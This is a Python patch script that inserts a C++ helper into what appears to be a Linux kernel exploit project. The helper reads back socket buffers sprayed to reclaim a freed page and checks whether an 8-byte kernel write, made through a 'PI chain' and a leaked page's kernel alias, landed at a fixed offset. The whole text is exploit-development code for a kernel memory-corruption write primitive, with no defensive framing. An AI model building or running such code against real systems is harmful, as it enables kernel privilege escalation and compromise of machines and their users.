p = r"ghostlock-app\src\core\support\util.cpp"
s = open(p, encoding='utf-8', newline='').read()
nl = "\r\n" if "\r\n" in s else "\n"

anchor = "    void dump_payload_windows(const char *tag) {"
assert anchor in s

func = nl.join([
    "    /* Read the payload back through the socket: the skbs queued on",
    "     * reclaim_sv[1] hold the very bytes the kernel copied, so any 8-byte write",
    "     * the PI chain performed through the payload page's kernel alias shows up",
    "     * here.  All queued skbs are scanned because the leaked page may be any of",
    "     * them. */",
    "    int32_t verify_payload_writeback(uint64_t expect_value) {",
    "        if (reclaim_sv[1] <= 0) {",
    "            pr_info(\"verify: no peer socket\\n\");",
    "            return -1;",
    "        }",
    "        static unsigned char buf[kernel::SKB_SEND_SIZE];",
    "        int32_t found = 0;",
    "        int32_t n = 0;",
    "        for (; n < 32; n++) {",
    "            ssize_t got = ::recv(reclaim_sv[1], buf, sizeof buf, MSG_DONTWAIT);",
    "            if (got <= 0) break;",
    "            uint64_t at_e60 = 0;",
    "            __builtin_memcpy(&at_e60, buf + 0xE60, sizeof at_e60);",
    "            if (at_e60 != 0) {",
    "                pr_info(\"verify: skb %d e60=%016llx (expect %016llx) %s\\n\", n,",
    "                        (unsigned long long) at_e60, (unsigned long long) expect_value,",
    "                        at_e60 == expect_value ? \"MATCH\" : \"different\");",
    "                found++;",
    "            }",
    "        }",
    "        pr_info(\"verify: received=%d skbs, written=%d\\n\", n, found);",
    "        return found;",
    "    }",
    "",
    anchor,
])
s = s.replace(anchor, func, 1)
open(p, 'w', encoding='utf-8', newline='').write(s)
print("verify_payload_writeback added")
